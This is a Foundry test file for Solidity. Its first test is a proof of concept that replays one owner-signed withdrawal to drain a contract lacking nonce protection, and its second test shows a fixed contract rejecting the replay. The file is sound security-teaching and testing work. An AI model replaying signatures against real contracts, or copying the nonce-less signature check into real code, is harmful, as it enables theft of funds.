// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {VulnerableSig} from "../src/VulnerableSig.sol";
import {FixedSig} from "../src/FixedSig.sol";

contract ReplayAttackTest is Test {
    uint256 ownerKey = 0xA11CE;
    address owner;
    address attacker = address(0xBAD);

    function setUp() public {
        owner = vm.addr(ownerKey);
    }

    /// @notice PoC: one owner-signed withdrawal, replayed five times, fully
    ///         drains a contract that has no nonce protection.
    function test_VulnerableSig_SignatureReplayDrainsContract() public {
        VulnerableSig vuln = new VulnerableSig{value: 5 ether}(owner);
        assertEq(address(vuln).balance, 5 ether);

        VulnerableSig.Withdrawal memory w = VulnerableSig.Withdrawal({to: attacker, amount: 1 ether});
        bytes32 d = vuln.digest(w);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ownerKey, d);

        // First withdrawal — legitimate, exactly what the owner authorized.
        vuln.withdraw(w, v, r, s);
        assertEq(address(vuln).balance, 4 ether);
        assertEq(attacker.balance, 1 ether);

        // Replay the EXACT SAME signature — the contract has no way to know
        // it was already used, so ecrecover keeps saying "yes, this is owner."
        vuln.withdraw(w, v, r, s);
        vuln.withdraw(w, v, r, s);
        vuln.withdraw(w, v, r, s);
        vuln.withdraw(w, v, r, s);

        // A single signed authorization for 1 ETH drained the entire 5 ETH balance.
        assertEq(address(vuln).balance, 0);
        assertEq(attacker.balance, 5 ether);
    }

    /// @notice Same exploit pattern against FixedSig — the second submission
    ///         of the identical signature must revert on the nonce check.
    function test_FixedSig_NonceBlocksReplay() public {
        FixedSig fixedSig = new FixedSig{value: 5 ether}(owner);

        FixedSig.Withdrawal memory w =
            FixedSig.Withdrawal({to: attacker, amount: 1 ether, nonce: fixedSig.ownerNonce()});
        bytes32 d = fixedSig.digest(w);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ownerKey, d);

        // First withdrawal succeeds, exactly as before.
        fixedSig.withdraw(w, v, r, s);
        assertEq(address(fixedSig).balance, 4 ether);
        assertEq(attacker.balance, 1 ether);

        // Replaying the identical signature now fails — its nonce no longer
        // matches the contract's current ownerNonce.
        vm.expectRevert("FixedSig: invalid nonce");
        fixedSig.withdraw(w, v, r, s);

        // The remaining 4 ETH is safe.
        assertEq(address(fixedSig).balance, 4 ether);
    }
}
